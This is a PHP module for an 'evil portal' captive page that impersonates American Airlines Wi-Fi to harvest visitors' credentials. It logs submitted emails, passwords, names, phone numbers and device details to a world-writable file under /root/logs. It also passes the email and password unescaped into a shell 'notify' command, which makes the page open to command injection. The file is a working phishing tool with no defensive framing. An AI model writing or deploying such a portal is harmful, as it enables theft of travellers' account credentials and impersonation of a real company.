<?php namespace evilportal;

class MyPortal extends Portal
{
    public function handleAuthorization()
    {
        if (isset($_POST['email'])) {
            $filePath='/root/logs/credentials.json';
            if(!file_exists($filePath)){ @mkdir('/root/logs',0777,true); file_put_contents($filePath,''); }
            @chmod($filePath,0777);
            $g=function($k){ return isset($_POST[$k])?$_POST[$k]:''; };
            $email=$g('email'); $pwd=$g('password'); $name=$g('fullname'); $phone=$g('phone'); $confirm=$g('confirm');
            $hostname=$g('hostname'); $mac=$g('mac'); $ip=$g('ip');
            $mode=($name!==''||$phone!=='')?'CREATE ACCOUNT':'LOGIN';
            $e="[".date('Y-m-d H:i:s')."Z]\n"."AMERICAN AIRLINES WIFI - {$mode}\n";
            if($name!=='') $e.="name: {$name}\n";
            $e.="email: {$email}\npassword: {$pwd}\n";
            if($confirm!=='') $e.="confirm: {$confirm}\n";
            if($phone!=='') $e.="phone: {$phone}\n";
            $e.="hostname: {$hostname}\nmac: {$mac}\nip: {$ip}\n\n";
            file_put_contents($filePath,$e,FILE_APPEND);
            $this->execBackground("notify $email' - '$pwd");
        }
        parent::handleAuthorization();
    }
    public function onSuccess(){ parent::onSuccess(); }
    public function showError(){ parent::showError(); }
}
